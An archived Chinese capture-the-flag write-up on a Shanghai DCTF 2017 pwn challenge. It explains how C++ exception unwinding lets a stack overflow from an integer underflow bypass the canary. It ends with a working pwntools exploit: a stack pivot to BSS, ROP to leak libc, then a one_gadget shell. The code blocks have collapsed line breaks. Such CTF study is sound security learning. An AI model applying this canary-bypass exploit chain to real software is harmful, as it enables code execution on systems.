---
title: Shanghai-DCTF-2017-pwn
author: f1r
blog_name: Flier's Blog
blog_url: https://f1r.github.io/
source_url: https://f1r.github.io/2017/11/30/Shanghai-DCTF-2017-pwn
published_at: '2017-11-30'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- PWN
- STACK
summary: Shanghai-DCTF-2017-pwn简单分析简单说一说程序漏洞不少，但是因为编译时加入的保护措施，导致大多数漏洞无法利用。比赛时一直惯性思维，认为有canary的函数就不会成功利用栈溢出进行攻击。回头才发现一个点，也算是一个比较少见的知识点，可以绕过canary的防护，从而对程序流程进行控制。
license: 版权归原作者所有
content_hash: sha256:e597ea39641bebac96c97ab37ba5fde6c5b5d889784a77475d4dc80fdfbf409e
---

> **原文标题**：Shanghai-DCTF-2017-pwn
> **作者 / 博客**：f1r（[Flier's Blog](https://f1r.github.io/)）
> **原文链接**：<https://f1r.github.io/2017/11/30/Shanghai-DCTF-2017-pwn>
> **发布日期**：2017-11-30 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简单分析

### 简单说一说

程序漏洞不少，但是因为编译时加入的保护措施，导致大多数漏洞无法利用。比赛时一直惯性思维，认为有canary的函数就不会成功利用栈溢出进行攻击。回头才发现一个点，也算是一个比较少见的知识点，可以绕过canary的防护，从而对程序流程进行控制。

### 程序流程

**flex_md5**、**flex_sha256**、**flex_sha1**、在**test security**这个选项中有堆溢出、栈溢出、格式化字符串漏洞

![](./images/01.png)

但是格式化字符串漏洞中的格式化串不可控

![](./images/02.png)

栈溢出虽然是结构化的写入，但是还是绕不过canary

![](./images/03.png)

堆溢出这里是一次溢出无返回，没能找到什么方法能够控制ip

### 漏洞代码

在**401148**这个函数处，有一个整型下溢

![](./images/04.png)

![](./images/05.png)

输入的**int**会**加1**后转为**unsigned int**

![](./images/06.png)

在读取charset时，buf在栈上，因此可以造成栈溢出

![](./images/07.png)

没有局部变量可以覆盖，且有canary保护

![](./images/08.png)

### c++ 异常处理机制 (Modern cpp)

#### 异常抛出

使用throw语句可以在代码块中的任何地方抛出异常。throw语句的操作数决定了异常的类型，可以是任何表达式，表达式结果的类型决定了抛出异常的类型。

#### 异常抓取

try块后面的catch块捕获任何异常。可以指定要捕获的异常类型，并且由关键字catch之后的括号中的异常声明确定。

```cpp
try {   // protected code} catch( ExceptionName e ) {  // code to handle ExceptionName exception}
```

#### 例子

```cpp
#include <iostream>using namespace std;double division(int a, int b) {   if( b == 0 ) {      throw "Division by zero condition!";   }   return (a/b);}int main () {   int x = 50;   int y = 0;   double z = 0;    try {      z = division(x, y);      cout << z << endl;   } catch (const char* msg) {     cerr << msg << endl;   }   return 0;}
```

g++进行编译，在main函数处出现了异常抓取模块

![](./images/09.png)

在**division**函数处出现了异常抛出模块

![](./images/10.webp)

#### 关键点

异常抛出后程序会如何执行呢？

##### 异常空间申请

![](./images/11.png)

##### 异常抛出

![](./images/12.png)

##### 异常抓取

**caller**(main)中抓取异常

![](./images/13.png)

**__cxa_begin_catch**

![](./images/14.png)

异常处理结束

![](./images/15.png)

跳转到

![](./images/16.png)

![](./images/17.png)

函数返回

![](./images/18.webp)

关键在于，此时的栈从哪里获得？是异常抛出函数**division()**的栈么，还是**main()**的栈？
可以看到，这时的栈是**main()**的栈

![](./images/19.png)

但是**main()**的rbp寄存器从哪里获得？
是在异常抛出函数**__cxa_throw()**中从**division()**的栈获得的。

但是，当栈已经发生溢出了呢？
答案是，它不管！

### 开始日题

整型溢出–>栈溢出–>异常处理–>stack_pivot–>ROP
**BUG_401148()异常抛出**

![](./images/20.webp)

**flex_md5()**异常处理

![](./images/21.webp)

### exp

```python
from pwn import *io=process("./pwn")context.arch = "x86_86"context.os = "linux"context.endian = "little"context.word_size = 64context.terminal = ['deepin-terminal','-x','sh','-c']libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')io.recvuntil("option:\n")io.sendline("1")print io.readline()io.sendline("No")io.sendline("yes")print io.recvuntil("length:")#gdb.attach(io)io.sendline('-2')print io.recvuntil("charset:")BSS_PIVOT=0x6061C0   payload1=p64(BSS_PIVOT)*37+p64(0x40150D)#overwrite stack ebp --> stack_pivot#gdb.attach(io)#pause()io.sendline(payload1)#gdb.attach(io)#pause()print io.recvuntil("\n")puts_plt=0x400BD0puts_got=0x606020readn=0x400F1E  pop_rdi=0x4044d3pop_rsi_r15=0x4044d1 #gdb.attach(io)payload2 =  p64(0)+p64(pop_rdi)+p64(puts_got) + p64(puts_plt) + p64(pop_rdi)+p64(BSS_PIVOT+0x50)+p64(pop_rsi_r15)+p64(1024)+p64(BSS_PIVOT+0x50)+p64(readn)# puts(put@got) -> readn_0x400f1e( stack_pivot + 0x50, 1024 ) one_gadget_addr to ret -> one_gadget#write pivot stack#pause()io.send(payload2)io.recvuntil("pattern:\n")puts=io.recvuntil("\n")[:-1]puts=puts.ljust(8,"\x00")puts=u64(puts)libc_base=puts-libc.symbols['puts']print "libc_base->",hex(libc_base)one_gadget=libc_base+0xd691fpayload3=p64(one_gadget)gdb.attach(io)pause()io.send(payload3) #one_gadget_addr send to stack ret#due to that the exception_handling program is define in func flex_md5_401500, faked ebp_save will be poped to ebp, when exception_handling program finishes, ip will be set to 'leave retn' so we can control ip and stack(stack pivot in bss) than leak and exec.io.interactive()
```
